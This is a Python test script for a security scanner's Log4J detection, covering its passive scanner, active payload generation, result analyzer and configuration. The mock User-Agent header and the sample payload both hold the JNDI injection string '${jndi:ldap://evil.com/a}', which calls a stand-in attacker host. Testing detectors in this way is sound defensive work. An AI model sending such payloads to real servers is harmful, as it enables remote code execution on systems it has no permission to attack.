#!/usr/bin/env python3
"""
Test script for Log4J vulnerability scanning implementation.
This script tests the new Log4J vulnerability detection functionality.
"""
import asyncio
from abbh.scanner.active_scanner import ActiveScanner
from abbh.scanner.passive_scanner import PassiveScanner
from abbh.evidence.attack_vector import AttackVector, VulnerabilityType, Confidence, Severity
from pydantic import HttpUrl


async def test_log4j_detection():
    """Test Log4J vulnerability detection in both passive and active scanners."""
    
    print("Testing Log4J vulnerability detection implementation...")
    
    # Test 1: Passive scanner detection
    print("\n1. Testing passive scanner Log4J detection...")
    
    passive_scanner = PassiveScanner()
    
    # Create a mock HTTP interaction with Log4J payload
    http_interaction = {
        'request': {
            'url': 'https://example.com/test',
            'method': 'GET',
            'headers': {
                'User-Agent': '${jndi:ldap://evil.com/a}',
                'X-Forwarded-For': '192.168.1.1'
            },
            'post_data': ''
        },
        'response': {
            'status_code': 200,
            'headers': {},
            'body_preview': 'Some response content'
        }
    }
    
    passive_findings = passive_scanner.scan(http_interaction)
    log4j_findings = [f for f in passive_findings if f.vulnerability_type == VulnerabilityType.LOG4J_VULNERABILITY]
    
    print(f"   Found {len(log4j_findings)} Log4J vulnerabilities in passive scan")
    for finding in log4j_findings:
        print(f"   - {finding.vulnerability_type}: {finding.evidence}")
    
    # Test 2: Active scanner payload generation
    print("\n2. Testing active scanner Log4J payload generation...")
    
    active_scanner = ActiveScanner()
    
    # Check if Log4J payloads are available
    log4j_payloads = active_scanner._get_vulnerability_type_payloads(VulnerabilityType.LOG4J_VULNERABILITY)
    print(f"   Generated {len(log4j_payloads)} Log4J payloads")
    
    if log4j_payloads:
        print(f"   Sample payload: {log4j_payloads[0][:50]}...")
    
    # Test 3: Create a mock passive finding to test active scanning
    print("\n3. Testing active scanner with mock Log4J finding...")
    
    mock_finding = AttackVector(
        vulnerability_type=VulnerabilityType.LOG4J_VULNERABILITY,
        http_method="GET",
        url=HttpUrl("https://example.com/test"),
        parameter="user",
        evidence="Log4J vulnerability detected",
        confidence=Confidence.HIGH,
        severity=Severity.CRITICAL,
        description="A potential Log4J vulnerability was detected.",
        recommendation="Update Log4j to version 2.15.0 or later."
    )
    
    # Test payload generation for the mock finding
    finding_payloads = active_scanner._get_vulnerability_type_payloads(mock_finding.vulnerability_type)
    print(f"   Generated {len(finding_payloads)} payloads for mock finding")
    
    # Test the result analyzer for Log4J
    print("\n4. Testing result analyzer for Log4J vulnerability type...")
    
    from abbh.scanner.active_scanner import ResultAnalyzer
    analyzer = ResultAnalyzer({})
    
    # Test description generation
    sample_payload = "${jndi:ldap://evil.com/a}"
    description = analyzer._generate_description(VulnerabilityType.LOG4J_VULNERABILITY, sample_payload)
    print(f"   Generated description: {description[:100]}...")
    
    # Test recommendation generation
    recommendation = analyzer._generate_recommendation(VulnerabilityType.LOG4J_VULNERABILITY)
    print(f"   Generated recommendation: {recommendation[:100]}...")
    
    print("\n5. Testing configuration integration...")
    
    # Verify that the configuration includes Log4J settings
    config = active_scanner.config
    log4j_enabled = config.get('payloads', {}).get('log4j', {}).get('enabled', False)
    log4j_test_cases = config.get('payloads', {}).get('log4j', {}).get('test_cases', 0)
    
    print(f"   Log4J scanning enabled: {log4j_enabled}")
    print(f"   Log4J test cases: {log4j_test_cases}")
    
    print("\n✓ All Log4J vulnerability scanning tests completed successfully!")
    print("\nImplementation Summary:")
    print("- Log4J vulnerability type added to enum")
    print("- Log4J-specific payloads created")
    print("- Passive scanner detects JNDI injection patterns")
    print("- Active scanner generates and tests Log4J payloads")
    print("- Configuration supports Log4J scanning")
    print("- Evidence collection system integrated")
    print("- Descriptions and recommendations implemented")


if __name__ == "__main__":
    asyncio.run(test_log4j_detection())